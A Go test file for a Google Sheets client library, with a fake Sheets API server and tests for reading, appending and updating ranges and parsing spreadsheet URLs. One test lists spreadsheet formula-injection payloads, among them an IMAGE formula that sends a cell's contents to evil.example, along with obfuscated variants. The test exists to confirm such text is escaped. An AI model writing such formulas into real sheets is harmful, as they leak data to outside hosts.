package google

import (
	"cmp"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"golang.org/x/oauth2"
	"google.golang.org/api/googleapi"
	"google.golang.org/api/option"
)

const testSheetID = "1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms"

// fakeSheets is the Sheets API over one spreadsheet, kept as Sheets keeps
// it: tabs of cells, each a value or a formula. A user-entered write is
// parsed as Sheets parses typing: a leading apostrophe keeps the rest text,
// a leading = is a formula, and a plain number is a number. An append finds
// the table in its range and inserts the rows below it.
type fakeSheets struct {
	t   *testing.T
	srv *httptest.Server

	mu      sync.Mutex
	title   string
	tabs    []*fakeTab
	calls   []string         // "METHOD path?query"
	tokens  []string         // each call's Authorization header
	bodies  []map[string]any // each write's request body
	limited int              // 429s still to answer
	missing bool             // answer every call 404
	onBatch func()           // runs, under mu, as a batchUpdate arrives
}

type fakeTab struct {
	id       int64
	title    string
	hidden   bool
	cols     int
	gridRows int // 0: 1000, or the rows held
	rows     [][]fakeCell
}

type fakeCell struct {
	v       any
	formula bool
}

func newFakeSheets(t *testing.T) (*fakeSheets, *Manager) {
	t.Helper()
	f := &fakeSheets{t: t, title: "S'more pipeline", tabs: []*fakeTab{
		{id: 0, title: "Pipeline", cols: 6},
		{id: 1873, title: "Q4 '26 notes", cols: 26, hidden: true},
	}}
	f.srv = httptest.NewServer(http.HandlerFunc(f.serve))
	t.Cleanup(f.srv.Close)
	m, err := NewManagerFromTokenSources(context.Background(), []AccountSource{
		{Alias: "smore", Email: "owner@makesmores.example", TokenSource: oauth2.StaticTokenSource(&oauth2.Token{AccessToken: "smore-access", TokenType: "Bearer"})},
		{Alias: "trifetch", Email: "owner@trifetch.example", TokenSource: oauth2.StaticTokenSource(&oauth2.Token{AccessToken: "trifetch-access", TokenType: "Bearer"})},
	}, option.WithEndpoint(f.srv.URL+"/"))
	if err != nil {
		t.Fatal(err)
	}
	return f, m
}

// set stores a tab's rows as values a person typed.
func (f *fakeSheets) set(tab string, rows ...[]any) {
	f.mu.Lock()
	defer f.mu.Unlock()
	tb := f.tab(tab)
	tb.rows = nil
	for _, r := range rows {
		var cells []fakeCell
		for _, v := range r {
			cells = append(cells, typed(v))
		}
		tb.rows = append(tb.rows, cells)
	}
}

func (f *fakeSheets) cell(tab string, row, col int) fakeCell {
	f.mu.Lock()
	defer f.mu.Unlock()
	tb := f.tab(tab)
	if row >= len(tb.rows) || col >= len(tb.rows[row]) {
		return fakeCell{}
	}
	return tb.rows[row][col]
}

func (f *fakeSheets) called() []string {
	f.mu.Lock()
	defer f.mu.Unlock()
	return slices.Clone(f.calls)
}

func (f *fakeSheets) tab(title string) *fakeTab {
	for _, tb := range f.tabs {
		if tb.title == title {
			return tb
		}
	}
	return nil
}

var a1Cell = regexp.MustCompile(`^([A-Z]*)([0-9]*)$`)

// parse reads an A1 range: its tab (the first when none is named) and its
// bounds, zero-based and inclusive, -1 for an open end.
func (f *fakeSheets) parse(rng string) (tb *fakeTab, r0, c0, r1, c1 int, ok bool) {
	name, cells := "", rng
	if i := strings.LastIndex(rng, "!"); i >= 0 {
		name, cells = rng[:i], rng[i+1:]
	} else if !regexp.MustCompile(`^[A-Z]+[0-9]*(:[A-Z]+[0-9]*)?$`).MatchString(rng) {
		name, cells = rng, ""
	}
	if strings.HasPrefix(name, "'") && strings.HasSuffix(name, "'") && len(name) >= 2 {
		name = strings.ReplaceAll(name[1:len(name)-1], "''", "'")
	}
	if name == "" {
		tb = f.tabs[0]
	} else if tb = f.tab(name); tb == nil {
		return nil, 0, 0, 0, 0, false
	}
	if cells == "" {
		return tb, 0, 0, -1, -1, true
	}
	from, to, _ := strings.Cut(cells, ":")
	if to == "" {
		to = from
	}
	point := func(s string, open int) (r, c int, ok bool) {
		m := a1Cell.FindStringSubmatch(s)
		if m == nil || m[1] == "" {
			return 0, 0, false
		}
		for _, ch := range m[1] {
			c = c*26 + int(ch-'A') + 1
		}
		c--
		r = open
		if m[2] != "" {
			n, _ := strconv.Atoi(m[2])
			r = n - 1
		}
		return r, c, true
	}
	var ok1, ok2 bool
	r0, c0, ok1 = point(from, 0)
	r1, c1, ok2 = point(to, -1)
	return tb, r0, c0, r1, c1, ok1 && ok2
}

func colName(c int) string {
	s := ""
	for c++; c > 0; c = (c - 1) / 26 {
		s = string(rune('A'+(c-1)%26)) + s
	}
	return s
}

func a1(tab string, r0, c0, r1, c1 int) string {
	return fmt.Sprintf("'%s'!%s%d:%s%d", strings.ReplaceAll(tab, "'", "''"), colName(c0), r0+1, colName(c1), r1+1)
}

// typed is a value as Sheets stores what a person typed: after an apostrophe,
// text; after =, a formula; after + or -, a number if it reads as one, else a
// formula (or Sheets' parse error, which is no better); else a number if it
// reads as one, else text.
func typed(v any) fakeCell {
	s, ok := v.(string)
	switch {
	case !ok:
		return fakeCell{v: v}
	case strings.HasPrefix(s, "'"):
		return fakeCell{v: s[1:]}
	case strings.HasPrefix(s, "="):
		return fakeCell{v: s, formula: true}
	}
	if n, ok := typedNumber(s); ok {
		return fakeCell{v: n}
	}
	if strings.HasPrefix(s, "+") || strings.HasPrefix(s, "-") {
		return fakeCell{v: s, formula: true}
	}
	return fakeCell{v: s}
}

// typedNumber reads typed text as a number, as the fake's Sheets does: a
// currency sign, thousands commas and a percent sign dropped.
func typedNumber(s string) (float64, bool) {
	n, err := strconv.ParseFloat(strings.NewReplacer("$", "", "€", "", ",", "", "%", "").Replace(s), 64)
	return n, err == nil
}

func (f *fakeSheets) serve(w http.ResponseWriter, r *http.Request) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.calls = append(f.calls, r.Method+" "+r.URL.Path+"?"+r.URL.RawQuery)
	f.tokens = append(f.tokens, r.Header.Get("Authorization"))
	w.Header().Set("Content-Type", "application/json")
	fail := func(code int, status string) {
		w.WriteHeader(code)
		fmt.Fprintf(w, `{"error":{"code":%d,"message":"%s","status":"%s"}}`, code, status, status)
	}
	if f.limited > 0 {
		f.limited--
		fail(http.StatusTooManyRequests, "RESOURCE_EXHAUSTED")
		return
	}
	rest, ok := strings.CutPrefix(r.URL.EscapedPath(), "/v4/spreadsheets/")
	if !ok {
		f.t.Errorf("unexpected %s %s", r.Method, r.URL.Path)
		fail(http.StatusNotFound, "NOT_FOUND")
		return
	}
	id, valuesPath, isValues := strings.Cut(rest, "/values/")
	id, batch := strings.CutSuffix(id, ":batchUpdate")
	if f.missing || id != testSheetID {
		fail(http.StatusNotFound, "NOT_FOUND")
		return
	}
	if batch && !isValues && r.Method == http.MethodPost {
		f.serveBatchUpdate(w, r)
		return
	}
	if !isValues {
		if r.Method != http.MethodGet || rest != id {
			f.t.Errorf("unexpected %s %s", r.Method, r.URL.Path)
		}
		f.serveSpreadsheet(w, r)
		return
	}
	rng, err := url.PathUnescape(valuesPath)
	if err != nil {
		fail(http.StatusBadRequest, "INVALID_ARGUMENT")
		return
	}
	appending := false
	if r.Method == http.MethodPost {
		rng, appending = strings.CutSuffix(rng, ":append")
	}
	tb, r0, c0, r1, c1, ok := f.parse(rng)
	if !ok {
		fail(http.StatusBadRequest, "INVALID_ARGUMENT")
		return
	}
	switch {
	case r.Method == http.MethodGet:
		f.serveRead(w, r, tb, r0, c0, r1, c1)
	case r.Method == http.MethodPut || appending:
		var body struct {
			MajorDimension string  `json:"majorDimension"`
			Values         [][]any `json:"values"`
		}
		raw, _ := io.ReadAll(r.Body)
		var generic map[string]any
		if json.Unmarshal(raw, &generic) != nil || json.Unmarshal(raw, &body) != nil {
			fail(http.StatusBadRequest, "INVALID_ARGUMENT")
			return
		}
		f.bodies = append(f.bodies, generic)
		input := r.URL.Query().Get("valueInputOption")
		if input != "USER_ENTERED" && input != "RAW" {
			fail(http.StatusBadRequest, "INVALID_ARGUMENT")
			return
		}
		if appending {
			f.serveAppend(w, r, tb, r0, c0, c1, input, body.Values)
		} else {
			f.write(tb, r0, c0, input, body.Values, false)
			rows, cols := len(body.Values), widest(body.Values)
			json.NewEncoder(w).Encode(map[string]any{"spreadsheetId": testSheetID, "updatedRange": a1(tb.title, r0, c0, r0+rows-1, c0+cols-1),
				"updatedRows": rows, "updatedColumns": cols, "updatedCells": cells(body.Values)})
		}
	default:
		f.t.Errorf("unexpected %s %s", r.Method, r.URL.Path)
		fail(http.StatusNotFound, "NOT_FOUND")
	}
}

func (f *fakeSheets) serveSpreadsheet(w http.ResponseWriter, r *http.Request) {
	if !strings.Contains(r.URL.Query().Get("fields"), "sheets.properties") {
		f.t.Errorf("the spreadsheet read asks for every field: %q", r.URL.RawQuery)
	}
	var sheets []map[string]any
	for i, tb := range f.tabs {
		sheets = append(sheets, map[string]any{"properties": map[string]any{"sheetId": tb.id, "title": tb.title, "index": i, "sheetType": "GRID", "hidden": tb.hidden,
			"gridProperties": map[string]any{"rowCount": max(cmp.Or(tb.gridRows, 1000), len(tb.rows)), "columnCount": tb.cols}}})
	}
	json.NewEncoder(w).Encode(map[string]any{"spreadsheetId": testSheetID, "spreadsheetUrl": "https://docs.google.com/spreadsheets/d/" + testSheetID + "/edit",
		"properties": map[string]any{"title": f.title}, "sheets": sheets})
}

// serveBatchUpdate applies addSheet and updateSheetProperties (title only)
// as Sheets does: a title another tab has, ignoring case, refuses the whole
// batch with a 400.
func (f *fakeSheets) serveBatchUpdate(w http.ResponseWriter, r *http.Request) {
	fail := func(msg string) {
		w.WriteHeader(http.StatusBadRequest)
		fmt.Fprintf(w, `{"error":{"code":400,"message":%q,"status":"INVALID_ARGUMENT"}}`, msg)
	}
	if f.onBatch != nil {
		f.onBatch()
	}
	raw, _ := io.ReadAll(r.Body)
	var generic map[string]any
	var body struct {
		Requests []struct {
			AddSheet *struct {
				Properties struct {
					Title          string `json:"title"`
					Index          *int   `json:"index"`
					GridProperties *struct {
						RowCount    int `json:"rowCount"`
						ColumnCount int `json:"columnCount"`
					} `json:"gridProperties"`
				} `json:"properties"`
			} `json:"addSheet"`
			UpdateSheetProperties *struct {
				Properties struct {
					SheetID *int64 `json:"sheetId"`
					Title   string `json:"title"`
				} `json:"properties"`
				Fields string `json:"fields"`
			} `json:"updateSheetProperties"`
		} `json:"requests"`
	}
	if json.Unmarshal(raw, &generic) != nil || json.Unmarshal(raw, &body) != nil || len(body.Requests) != 1 {
		fail("one request a batch")
		return
	}
	f.bodies = append(f.bodies, generic)
	used := func(title string, self int64) bool {
		for _, tb := range f.tabs {
			if tb.id != self && strings.EqualFold(tb.title, title) {
				return true
			}
		}
		return false
	}
	props := func(tb *fakeTab) map[string]any {
		i := slices.Index(f.tabs, tb)
		return map[string]any{"sheetId": tb.id, "title": tb.title, "index": i, "sheetType": "GRID", "hidden": tb.hidden,
			"gridProperties": map[string]any{"rowCount": cmp.Or(tb.gridRows, 1000), "columnCount": tb.cols}}
	}
	switch req := body.Requests[0]; {
	case req.AddSheet != nil:
		p := req.AddSheet.Properties
		if p.Title == "" || used(p.Title, -1) {
			fail("A sheet with the name \"" + p.Title + "\" already exists.")
			return
		}
		tb := &fakeTab{id: 1000 + int64(len(f.tabs)), title: p.Title, cols: 26, gridRows: 1000}
		if g := p.GridProperties; g != nil {
			tb.gridRows, tb.cols = cmp.Or(g.RowCount, 1000), cmp.Or(g.ColumnCount, 26)
		}
		at := len(f.tabs)
		if p.Index != nil {
			if *p.Index > len(f.tabs) {
				fail("index past the last sheet")
				return
			}
			at = *p.Index
		}
		f.tabs = slices.Insert(f.tabs, at, tb)
		json.NewEncoder(w).Encode(map[string]any{"spreadsheetId": testSheetID, "replies": []any{map[string]any{"addSheet": map[string]any{"properties": props(tb)}}}})
	case req.UpdateSheetProperties != nil:
		u := req.UpdateSheetProperties
		if u.Fields != "title" || u.Properties.SheetID == nil {
			fail("fields is title and sheetId is set")
			return
		}
		i := slices.IndexFunc(f.tabs, func(tb *fakeTab) bool { return tb.id == *u.Properties.SheetID })
		if i < 0 || u.Properties.Title == "" || used(u.Properties.Title, *u.Properties.SheetID) {
			fail("bad rename")
			return
		}
		f.tabs[i].title = u.Properties.Title
		json.NewEncoder(w).Encode(map[string]any{"spreadsheetId": testSheetID, "replies": []any{map[string]any{}}})
	default:
		fail("unknown request")
	}
}

// serveRead answers a range's values as Sheets does: trailing empty rows and
// columns left out, formulas computed or as written.
func (f *fakeSheets) serveRead(w http.ResponseWriter, r *http.Request, tb *fakeTab, r0, c0, r1, c1 int) {
	render := r.URL.Query().Get("valueRenderOption")
	// Google names the range asked for, an open end as far as the grid goes.
	shown := a1(tb.title, r0, c0, r1, c1)
	if r1 < 0 || c1 < 0 {
		shown = a1(tb.title, r0, c0, max(r1, 999), max(c1, tb.cols-1))
	}
	if r1 < 0 || r1 >= len(tb.rows) {
		r1 = len(tb.rows) - 1
	}
	var values [][]any
	for i := r0; i <= r1; i++ {
		row := []any{}
		for j := c0; j < len(tb.rows[i]) && (c1 < 0 || j <= c1); j++ {
			c := tb.rows[i][j]
			switch {
			case c.formula && render != "FORMULA":
				row = append(row, "(computed)")
			case c.v == nil:
				row = append(row, "")
			case render == "FORMATTED_VALUE":
				row = append(row, fmt.Sprint(c.v))
			default:
				row = append(row, c.v)
			}
		}
		for len(row) > 0 && row[len(row)-1] == "" {
			row = row[:len(row)-1]
		}
		values = append(values, row)
	}
	for len(values) > 0 && len(values[len(values)-1]) == 0 {
		values = values[:len(values)-1]
	}
	out := map[string]any{"range": shown, "majorDimension": "ROWS"}
	if len(values) > 0 {
		out["values"] = values
	}
	json.NewEncoder(w).Encode(out)
}

// serveAppend finds the table as Sheets does: the first block of rows in a
// row holding a value in the range's columns; the new rows go below it, from
// the range's first column, inserted so the rows below move down.
func (f *fakeSheets) serveAppend(w http.ResponseWriter, r *http.Request, tb *fakeTab, r0, c0, c1 int, input string, values [][]any) {
	if got := r.URL.Query().Get("insertDataOption"); got != "INSERT_ROWS" {
		f.t.Errorf("append's insertDataOption is %q, want INSERT_ROWS", got)
	}
	filled := func(i int) bool {
		for j := c0; i < len(tb.rows) && j < len(tb.rows[i]) && (c1 < 0 || j <= c1); j++ {
			if tb.rows[i][j].v != nil && tb.rows[i][j].v != "" {
				return true
			}
		}
		return false
	}
	first := r0
	for first < len(tb.rows) && !filled(first) {
		first++
	}
	last := r0 - 1
	if first < len(tb.rows) {
		for last = first; filled(last + 1); last++ {
		}
		r0 = first
	}
	at := last + 1
	f.write(tb, at, c0, input, values, true)
	cols := widest(values)
	json.NewEncoder(w).Encode(map[string]any{"spreadsheetId": testSheetID, "tableRange": a1(tb.title, r0, c0, max(r0, last), c0+cols-1),
		"updates": map[string]any{"spreadsheetId": testSheetID, "updatedRange": a1(tb.title, at, c0, at+len(values)-1, c0+cols-1),
			"updatedRows": len(values), "updatedColumns": cols, "updatedCells": cells(values)}})
}

// write puts values at row at, column c0: a null leaves a cell as it is.
// insert moves the rows from at down first.
func (f *fakeSheets) write(tb *fakeTab, at, c0 int, input string, values [][]any, insert bool) {
	if insert && at < len(tb.rows) {
		tb.rows = slices.Insert(tb.rows, at, make([][]fakeCell, len(values))...)
	}
	for i, row := range values {
		for len(tb.rows) <= at+i {
			tb.rows = append(tb.rows, nil)
		}
		for j, v := range row {
			for len(tb.rows[at+i]) <= c0+j {
				tb.rows[at+i] = append(tb.rows[at+i], fakeCell{})
			}
			if v == nil {
				continue
			}
			if input == "RAW" {
				tb.rows[at+i][c0+j] = fakeCell{v: v}
			} else {
				tb.rows[at+i][c0+j] = typed(v)
			}
		}
	}
}

func widest(rows [][]any) int {
	n := 0
	for _, r := range rows {
		n = max(n, len(r))
	}
	return n
}

func cells(rows [][]any) int {
	n := 0
	for _, r := range rows {
		n += len(r)
	}
	return n
}

func TestDefaultScopesIncludeSheets(t *testing.T) {
	want := "https://www.googleapis.com/auth/spreadsheets"
	if !slices.Equal(SheetsScopes(), []string{want}) {
		t.Fatalf("SheetsScopes() = %v", SheetsScopes())
	}
	if !slices.Contains(DefaultGoogleScopes(), want) {
		t.Errorf("default scopes lack %s: %v", want, DefaultGoogleScopes())
	}
	n := 0
	for _, s := range DefaultGoogleScopes() {
		if s == want {
			n++
		}
	}
	if n != 1 {
		t.Errorf("default scopes list %s %d times", want, n)
	}
}

func TestListSheetTabs(t *testing.T) {
	f, m := newFakeSheets(t)
	got, err := m.ListSheetTabs(context.Background(), "smore", testSheetID)
	if err != nil {
		t.Fatal(err)
	}
	want := Spreadsheet{SpreadsheetID: testSheetID, Title: "S'more pipeline", URL: "https://docs.google.com/spreadsheets/d/" + testSheetID + "/edit", Tabs: []SheetTab{
		{ID: 0, Title: "Pipeline", Index: 0, Type: "GRID", Rows: 1000, Columns: 6},
		{ID: 1873, Title: "Q4 '26 notes", Index: 1, Type: "GRID", Rows: 1000, Columns: 26, Hidden: true},
	}}
	if fmt.Sprintf("%+v", got) != fmt.Sprintf("%+v", want) {
		t.Errorf("ListSheetTabs() =\n %+v\nwant\n %+v", got, want)
	}
	if calls := f.called(); len(calls) != 1 || !strings.HasPrefix(calls[0], "GET /v4/spreadsheets/"+testSheetID+"?") {
		t.Errorf("calls = %v", calls)
	}
}

// Each call goes to the account it names, with that account's token.
func TestSheetsCallsUseTheNamedAccount(t *testing.T) {
	f, m := newFakeSheets(t)
	for _, account := range []string{"trifetch", "owner@makesmores.example"} {
		if _, err := m.ListSheetTabs(context.Background(), account, testSheetID); err != nil {
			t.Fatal(err)
		}
	}
	if want := []string{"Bearer trifetch-access", "Bearer smore-access"}; !slices.Equal(f.tokens, want) {
		t.Errorf("tokens = %v, want %v", f.tokens, want)
	}
	if _, err := m.ListSheetTabs(context.Background(), "aligned", testSheetID); !errors.Is(err, ErrAccountNotFound) {
		t.Errorf("an account the Manager doesn't hold: %v, want ErrAccountNotFound", err)
	}
	if len(f.called()) != 2 {
		t.Errorf("an unknown account reached Google: %v", f.called())
	}
}

func TestSpreadsheetIDFromURL(t *testing.T) {
	for _, in := range []string{
		testSheetID,
		"  " + testSheetID + "\n",
		"https://docs.google.com/spreadsheets/d/" + testSheetID + "/edit#gid=1873",
		"https://docs.google.com/spreadsheets/u/1/d/" + testSheetID + "/edit?usp=sharing",
	} {
		if got, err := cleanSpreadsheetID(in); err != nil || got != testSheetID {
			t.Errorf("cleanSpreadsheetID(%q) = %q, %v", in, got, err)
		}
	}
	for _, in := range []string{
		"", "short", testSheetID + "/values", "../" + testSheetID,
		"https://evil.example/spreadsheets/d/" + testSheetID + "/edit",
		"https://docs.google.com/document/d/" + testSheetID + "/edit",
		"http://docs.google.com/spreadsheets/d/" + testSheetID,
	} {
		if got, err := cleanSpreadsheetID(in); !errors.Is(err, ErrInvalidInput) {
			t.Errorf("cleanSpreadsheetID(%q) = %q, %v, want ErrInvalidInput", in, got, err)
		}
	}
}

func TestReadSheetRange(t *testing.T) {
	f, m := newFakeSheets(t)
	f.set("Pipeline",
		[]any{"Company", "Stage", "Value", "Next"},
		[]any{"Greenix", "Demo", 1200.5, "=TODAY()+7"},
		[]any{"Recon", "Contract", 48000},
	)
	got, err := m.ReadSheetRange(context.Background(), "smore", testSheetID, SheetReadRequest{Range: "Pipeline!A1:F50"})
	if err != nil {
		t.Fatal(err)
	}
	want := `{"spreadsheet_id":"` + testSheetID + `","range":"'Pipeline'!A1:F50","values":[["Company","Stage","Value","Next"],["Greenix","Demo","1200.5","(computed)"],["Recon","Contract","48000"]],"total_rows":3}`
	if b, _ := json.Marshal(got); string(b) != want {
		t.Errorf("ReadSheetRange() = %s\nwant %s", b, want)
	}
	q := query(t, f.called()[0])
	if q.Get("valueRenderOption") != "FORMATTED_VALUE" || q.Get("majorDimension") != "ROWS" || q.Has("dateTimeRenderOption") {
		t.Errorf("read query = %v", q)
	}

	got, err = m.ReadSheetRange(context.Background(), "smore", testSheetID, SheetReadRequest{Range: "Pipeline!B2:D", Render: "formula"})
	if err != nil {
		t.Fatal(err)
	}
	if b, _ := json.Marshal(got.Values); string(b) != `[["Demo",1200.5,"=TODAY()+7"],["Contract",48000]]` {
		t.Errorf("formula read = %s", b)
	}
	if q := query(t, f.called()[1]); q.Get("valueRenderOption") != "FORMULA" || q.Get("dateTimeRenderOption") != "FORMATTED_STRING" {
		t.Errorf("formula read query = %v", q)
	}
	if _, err := m.ReadSheetRange(context.Background(), "smore", testSheetID, SheetReadRequest{Range: "Pipeline", Render: "unformatted"}); err != nil {
		t.Fatal(err)
	}
	if q := query(t, f.called()[2]); q.Get("valueRenderOption") != "UNFORMATTED_VALUE" {
		t.Errorf("unformatted read query = %v", q)
	}
}

// A tab's name in quotes, with a quote and a slash in it, reaches Google
// as one path segment.
func TestReadSheetRangeQuotedTab(t *testing.T) {
	f, m := newFakeSheets(t)
	f.tabs = append(f.tabs, &fakeTab{id: 9, title: "Q1/Q2 'plan'", cols: 3})
	f.set("Q1/Q2 'plan'", []any{"a", "b"})
	got, err := m.ReadSheetRange(context.Background(), "smore", testSheetID, SheetReadRequest{Range: "'Q1/Q2 ''plan'''!A1:B1"})
	if err != nil {
		t.Fatal(err)
	}
	if b, _ := json.Marshal(got.Values); string(b) != `[["a","b"]]` {
		t.Errorf("values = %s", b)
	}
}

// A bare range that reads as a cell but is a tab's name (Q4, FY2026) goes as
// that tab, quoted; one that isn't a tab's name goes as it is, a cell of the
// first tab. A bare range that can't be a cell is never looked up.
func TestSheetTabNamedLikeACell(t *testing.T) {
	f, m := newFakeSheets(t)
	f.tabs = append(f.tabs, &fakeTab{id: 42, title: "Q4", cols: 3})
	f.set("Q4", []any{"Deal", "Value"})
	f.set("Pipeline", []any{"Company"})
	got, err := m.AppendSheetRows(context.Background(), "smore", testSheetID, SheetWriteRequest{Range: "q4", Rows: [][]any{{"Recon", 48000}}})
	if err != nil {
		t.Fatal(err)
	}
	if got.UpdatedRange != "'Q4'!A2:B2" {
		t.Errorf("appended to %s, want the Q4 tab's A2:B2", got.UpdatedRange)
	}
	if c := f.cell("Q4", 1, 0); c.v != "Recon" {
		t.Errorf("Q4!A2 = %+v", c)
	}
	calls := f.called()
	if len(calls) != 2 || !strings.HasPrefix(calls[0], "GET /v4/spreadsheets/"+testSheetID+"?") || query(t, calls[0]).Get("fields") != "sheets.properties.title" ||
		!strings.HasPrefix(calls[1], "POST /v4/spreadsheets/"+testSheetID+"/values/'Q4':append?") {
		t.Errorf("calls = %v", calls)
	}

	read, err := m.ReadSheetRange(context.Background(), "smore", testSheetID, SheetReadRequest{Range: "A1"})
	if err != nil {
		t.Fatal(err)
	}
	if b, _ := json.Marshal(read.Values); string(b) != `[["Company"]]` || !strings.HasSuffix(f.called()[3], "/values/A1?"+strings.SplitN(f.called()[3], "?", 2)[1]) {
		t.Errorf("A1 read %s from %v; want the first tab's A1", b, f.called())
	}
	before := len(f.called())
	if _, err := m.ReadSheetRange(context.Background(), "smore", testSheetID, SheetReadRequest{Range: "Pipeline"}); err != nil {
		t.Fatal(err)
	}
	if n := len(f.called()) - before; n != 1 {
		t.Errorf("a tab's plain name took %d calls, want 1", n)
	}
}

func TestReadSheetRangeEmptyAndLimit(t *testing.T) {
	f, m := newFakeSheets(t)
	got, err := m.ReadSheetRange(context.Background(), "smore", testSheetID, SheetReadRequest{Range: "Pipeline"})
	if err != nil {
		t.Fatal(err)
	}
	if b, _ := json.Marshal(got); !strings.Contains(string(b), `"values":[],"total_rows":0`) {
		t.Errorf("an empty range = %s; want values [] and no null", b)
	}
	var rows [][]any
	for i := range 12 {
		rows = append(rows, []any{fmt.Sprint("row ", i)})
	}
	f.set("Pipeline", rows...)
	got, err = m.ReadSheetRange(context.Background(), "smore", testSheetID, SheetReadRequest{Range: "Pipeline!A:A", Limit: 5})
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Values) != 5 || got.TotalRows != 12 || !got.Truncated || got.Values[4][0] != "row 4" {
		t.Errorf("limited read = %+v", got)
	}
}

func TestAppendSheetRows(t *testing.T) {
	f, m := newFakeSheets(t)
	f.set("Pipeline",
		[]any{"Company", "Stage", "Value"},
		[]any{"Greenix", "Demo", 1200},
		[]any{},
		[]any{"", "", "", "", "", "Totals below the table"},
	)
	got, err := m.AppendSheetRows(context.Background(), "smore", testSheetID, SheetWriteRequest{
		Range: "Pipeline!A:C",
		Rows:  [][]any{{"Recon", "Contract", 48000}, {"Acme", "Lead", "12.5%", nil, true}},
	})
	if err != nil {
		t.Fatal(err)
	}
	want := SheetWriteResult{SpreadsheetID: testSheetID, UpdatedRange: "'Pipeline'!A3:E4", UpdatedRows: 2, UpdatedColumns: 5, UpdatedCells: 8, TableRange: "'Pipeline'!A1:E2"}
	if got != want {
		t.Errorf("AppendSheetRows() = %+v, want %+v", got, want)
	}
	if c := f.cell("Pipeline", 2, 0); c.v != "Recon" {
		t.Errorf("A3 = %+v, want Recon", c)
	}
	if c := f.cell("Pipeline", 2, 2); c.v != float64(48000) {
		t.Errorf("C3 = %+v, want 48000", c)
	}
	if c := f.cell("Pipeline", 3, 4); c.v != true {
		t.Errorf("E4 = %+v, want true", c)
	}
	if c := f.cell("Pipeline", 5, 5); c.v != "Totals below the table" {
		t.Errorf("the row below the table was overwritten or not moved down: F6 = %+v", c)
	}
	call := f.called()[0]
	if !strings.HasPrefix(call, "POST /v4/spreadsheets/"+testSheetID+"/values/Pipeline!A:C:append?") {
		t.Errorf("call = %s", call)
	}
	if q := query(t, call); q.Get("valueInputOption") != "USER_ENTERED" || q.Get("insertDataOption") != "INSERT_ROWS" {
		t.Errorf("append query = %v", q)
	}
	if b, _ := json.Marshal(f.bodies[0]); string(b) != `{"majorDimension":"ROWS","values":[["Recon","Contract",48000],["Acme","Lead","12.5%",null,true]]}` {
		t.Errorf("append body = %s", b)
	}
}

// Text that would run as a formula is written as text unless the call asks
// for formulas; a plain number stays a number either way.
func TestSheetWritesKeepFormulaTextAsText(t *testing.T) {
	f, m := newFakeSheets(t)
	hostile := []any{`=IMAGE("https://evil.example/?"&A1)`, "+1 555 0100", "-follow up", "@ops", " =HYPERLINK(1)", "\u00a0=IMPORTXML(1)", "\u200b=IMAGE(1)",
		"\v=IMAGE(1)", "＝IMAGE(1)", "-12.5", "+3%", "1,200", "-$1,200.00", "-€50", "'quoted", "plain"}
	if _, err := m.UpdateSheetRange(context.Background(), "smore", testSheetID, SheetWriteRequest{Range: "Pipeline!A1", Rows: [][]any{hostile}}); err != nil {
		t.Fatal(err)
	}
	sent := f.bodies[0]["values"].([]any)[0].([]any)
	wantSent := []any{`'=IMAGE("https://evil.example/?"&A1)`, "'+1 555 0100", "'-follow up", "'@ops", "' =HYPERLINK(1)", "'\u00a0=IMPORTXML(1)", "'\u200b=IMAGE(1)",
		"'\v=IMAGE(1)", "'＝IMAGE(1)", "-12.5", "+3%", "1,200", "-$1,200.00", "-€50", "'quoted", "plain"}
	if fmt.Sprintf("%q", sent) != fmt.Sprintf("%q", wantSent) {
		t.Errorf("sent %q\nwant %q", sent, wantSent)
	}
	if c := f.cell("Pipeline", 0, 0); c.formula || c.v != hostile[0] {
		t.Errorf("A1 = %+v, want the text %q", c, hostile[0])
	}
	if c := f.cell("Pipeline", 0, 1); c.formula || c.v != "+1 555 0100" {
		t.Errorf("B1 = %+v, want the text", c)
	}
	if c := f.cell("Pipeline", 0, 12); c.formula || c.v != float64(-1200) {
		t.Errorf("M1 = %+v, want the number -1200", c)
	}

	if _, err := m.UpdateSheetRange(context.Background(), "smore", testSheetID, SheetWriteRequest{Range: "Pipeline!A2", Rows: [][]any{{"=SUM(C1:C9)"}}, Formulas: true}); err != nil {
		t.Fatal(err)
	}
	if c := f.cell("Pipeline", 1, 0); !c.formula || c.v != "=SUM(C1:C9)" {
		t.Errorf("A2 with formulas = %+v, want the formula", c)
	}

	if _, err := m.AppendSheetRows(context.Background(), "smore", testSheetID, SheetWriteRequest{Range: "Pipeline", Rows: [][]any{{"=1+1", "007"}}, Input: SheetInputRaw}); err != nil {
		t.Fatal(err)
	}
	if q := query(t, f.called()[2]); q.Get("valueInputOption") != "RAW" {
		t.Errorf("raw append query = %v", q)
	}
	if b, _ := json.Marshal(f.bodies[2]["values"]); string(b) != `[["=1+1","007"]]` {
		t.Errorf("raw input is sent as given: %s", b)
	}
	if c := f.cell("Pipeline", 2, 1); c.v != "007" {
		t.Errorf("raw 007 = %+v, want the text", c)
	}
}

func TestUpdateSheetRange(t *testing.T) {
	f, m := newFakeSheets(t)
	f.set("Pipeline", []any{"Company", "Stage"}, []any{"Greenix", "Demo"}, []any{"Recon", "Lead"})
	got, err := m.UpdateSheetRange(context.Background(), "trifetch", "https://docs.google.com/spreadsheets/d/"+testSheetID+"/edit", SheetWriteRequest{
		Range: "Pipeline!B2:C3",
		Rows:  [][]any{{"Won", "2026-12-02"}, {nil, ""}},
	})
	if err != nil {
		t.Fatal(err)
	}
	if want := (SheetWriteResult{SpreadsheetID: testSheetID, UpdatedRange: "'Pipeline'!B2:C3", UpdatedRows: 2, UpdatedColumns: 2, UpdatedCells: 4}); got != want {
		t.Errorf("UpdateSheetRange() = %+v, want %+v", got, want)
	}
	if c := f.cell("Pipeline", 1, 1); c.v != "Won" {
		t.Errorf("B2 = %+v", c)
	}
	if c := f.cell("Pipeline", 2, 1); c.v != "Lead" {
		t.Errorf("a null changed B3: %+v", c)
	}
	call := f.called()[0]
	if !strings.HasPrefix(call, "PUT /v4/spreadsheets/"+testSheetID+"/values/Pipeline!B2:C3?") || query(t, call).Get("valueInputOption") != "USER_ENTERED" {
		t.Errorf("call = %s", call)
	}
	if f.tokens[0] != "Bearer trifetch-access" {
		t.Errorf("token = %s", f.tokens[0])
	}
}

// What's wrong with a call is refused before Google, naming the field and
// never its value.
func TestSheetsRefuseBadInputBeforeGoogle(t *testing.T) {
